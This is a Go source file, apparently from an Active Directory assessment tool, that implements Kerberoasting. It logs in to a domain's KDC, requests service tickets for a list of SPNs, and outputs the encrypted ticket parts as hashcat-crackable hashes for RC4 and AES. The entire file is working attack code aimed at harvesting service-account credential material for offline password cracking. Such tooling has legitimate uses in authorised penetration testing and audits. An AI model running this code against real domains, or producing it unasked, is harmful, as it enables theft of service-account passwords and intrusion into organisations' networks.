// Package kerberoast actively requests Kerberos service tickets (TGS-REQ) for a list of
// SPNs and extracts the still-service-key-encrypted part as a hashcat/john-crackable hash.
// This is Kerberoasting: no special rights are needed, any authenticated domain account can
// request a service ticket for any other account's SPN, and the KDC happily hands back a
// ticket encrypted with the target service account's own key - crackable offline if that
// account's password is weak. Nothing here ever attempts to decrypt or crack a hash itself.
package kerberoast

import (
	"encoding/hex"
	"fmt"
	"strings"
	"time"

	"github.com/Adarsh-S-R/KeylineAD/internal/krb"
	"github.com/Adarsh-S-R/KeylineAD/internal/model"
	"github.com/jcmturner/gokrb5/v8/client"
	"github.com/jcmturner/gokrb5/v8/config"
)

// Target is one SPN to roast and the sAMAccountName of the account that owns it. The KDC never
// says whose key encrypted a ticket, and an AES key is salted with that account's name, so an AES
// hash without it cannot be cracked.
type Target struct {
	SPN     string
	Account string
}

// Hash is one successfully extracted, still-encrypted service ticket.
type Hash struct {
	SAMAccountName string
	SPN            string
	EType          int32
	Hashcat        string
}

// Failure records one SPN that could not be roasted (e.g. principal unknown, SPN stale).
type Failure struct {
	SPN string
	Err error
}

// Roast requests a service ticket for each target using the scan's own credentials and
// extracts the encrypted part. It does not stop on a single SPN's failure.
func Roast(cfg *model.ScanConfig, targets []Target) ([]Hash, []Failure) {
	server := cfg.Server
	if server == "" {
		server = cfg.Domain
	}
	kconf, err := config.NewFromString(krb5ConfText(cfg.Domain, server))
	if err != nil {
		return nil, []Failure{{Err: fmt.Errorf("build krb5 config: %w", err)}}
	}

	var cl *client.Client
	hint := "" // added to a failed logon
	switch {
	case cfg.CCachePath != "":
		cc, err := krb.LoadCCache(cfg.CCachePath, time.Now())
		if err != nil {
			return nil, []Failure{{Err: fmt.Errorf("--ccache: %w", err)}}
		}
		hint = krb.RealmHint(cc, cfg.Domain)
		cl, err = client.NewFromCCache(cc, kconf)
		if err != nil {
			return nil, []Failure{{Err: fmt.Errorf("ccache client: %w%s", err, hint)}}
		}
	case cfg.NTHash != "":
		return nil, []Failure{{Err: fmt.Errorf("kerberoast needs a password or --ccache: an NT hash alone can't derive the RC4 Kerberos key through this client's API")}}
	case cfg.Password != "":
		cl = client.NewWithPassword(principalName(cfg.Username, cfg.Domain), strings.ToUpper(cfg.Domain), cfg.Password, kconf, client.DisablePAFXFAST(true))
	default:
		return nil, []Failure{{Err: fmt.Errorf("kerberoast needs --password or --ccache")}}
	}
	defer cl.Destroy()

	if err := cl.Login(); err != nil {
		if strings.Contains(err.Error(), "KDC_ERR_C_PRINCIPAL_UNKNOWN") {
			hint = fmt.Sprintf(" (the domain %s has no logon name %q; use the sAMAccountName of one of its accounts)", cfg.Domain, cl.Credentials.UserName())
		}
		return nil, []Failure{{Err: fmt.Errorf("kerberos AS-REQ failed: %w%s", err, hint)}}
	}

	var hashes []Hash
	var fails []Failure
	for _, t := range targets {
		tkt, _, err := cl.GetServiceTicket(t.SPN)
		if err != nil {
			if hint != "" {
				err = fmt.Errorf("%w%s", err, hint)
			}
			fails = append(fails, Failure{SPN: t.SPN, Err: err})
			continue
		}
		h, err := hashcatFormat(t.Account, tkt.Realm, t.SPN, tkt.EncPart.EType, tkt.EncPart.Cipher)
		if err != nil {
			fails = append(fails, Failure{SPN: t.SPN, Err: err})
			continue
		}
		hashes = append(hashes, Hash{SAMAccountName: t.Account, SPN: t.SPN, EType: tkt.EncPart.EType, Hashcat: h})
	}
	return hashes, fails
}

// principalName is the name to ask the KDC of domain for: the logon name alone. Kerberos knows
// neither DOMAIN\user nor the domain part of user@domain, which the realm already says. Another
// suffix stays: it may be one of the userPrincipalName suffixes the domain uses.
func principalName(username, domain string) string {
	name := strings.TrimSpace(username)
	if _, user, ok := strings.Cut(name, `\`); ok {
		return user
	}
	if user, suffix, ok := strings.Cut(name, "@"); ok {
		// Without a dot it is the domain's NetBIOS name.
		if suffix = strings.TrimSuffix(suffix, "."); !strings.Contains(suffix, ".") || strings.EqualFold(suffix, strings.TrimSuffix(domain, ".")) {
			return user
		}
	}
	return name
}

// aesChecksumLen is the truncated HMAC-SHA1-96 that ends an RFC 3962 (AES) ciphertext.
const aesChecksumLen = 12

// hashcatFormat matches hashcat modes 13100 (RC4, etype 23), 19600 (AES128, etype 17) and
// 19700 (AES256, etype 18) for a TGS-REP. account is the service account that owns the SPN, not
// the user who asked for the ticket.
//
// RC4 (RFC 4757) puts a 16-byte checksum before the encrypted data; AES puts a 12-byte one after
// it. hashcat wants the checksum first in both. It also builds the AES key salt from the realm
// and account fields, so AES needs the real account name; for RC4 the name is only a label.
func hashcatFormat(account, realm, spn string, et int32, cipher []byte) (string, error) {
	spn = strings.ReplaceAll(spn, ":", "~") // ':' separates hash and password in cracker output
	switch et {
	case 23:
		if len(cipher) < 17 {
			return "", fmt.Errorf("RC4 ciphertext too short (%d bytes)", len(cipher))
		}
		if account == "" {
			account = "unknown"
		}
		return fmt.Sprintf("$krb5tgs$23$*%s$%s$%s*$%s$%s", account, realm, spn, hex.EncodeToString(cipher[:16]), hex.EncodeToString(cipher[16:])), nil
	case 17, 18:
		if account == "" {
			return "", fmt.Errorf("the ticket uses AES, whose key is salted with the service account's name: pass --account <sAMAccountName>, or use --scan-id")
		}
		n := len(cipher) - aesChecksumLen
		if n < 1 {
			return "", fmt.Errorf("AES ciphertext too short (%d bytes)", len(cipher))
		}
		return fmt.Sprintf("$krb5tgs$%d$%s$%s$*%s*$%s$%s", et, account, realm, spn, hex.EncodeToString(cipher[n:]), hex.EncodeToString(cipher[:n])), nil
	default:
		return "", fmt.Errorf("unsupported ticket encryption type %d (expected RC4-HMAC 23, AES128 17, or AES256 18)", et)
	}
}

func krb5ConfText(domain, kdc string) string {
	realm := strings.ToUpper(domain)
	return fmt.Sprintf("[libdefaults]\n  default_realm = %s\n  dns_lookup_kdc = false\n  dns_lookup_realm = false\n  rdns = false\n\n[realms]\n  %s = {\n    kdc = %s\n  }\n\n[domain_realm]\n  .%s = %s\n  %s = %s\n",
		realm, realm, kdc, strings.ToLower(domain), realm, strings.ToLower(domain), realm)
}
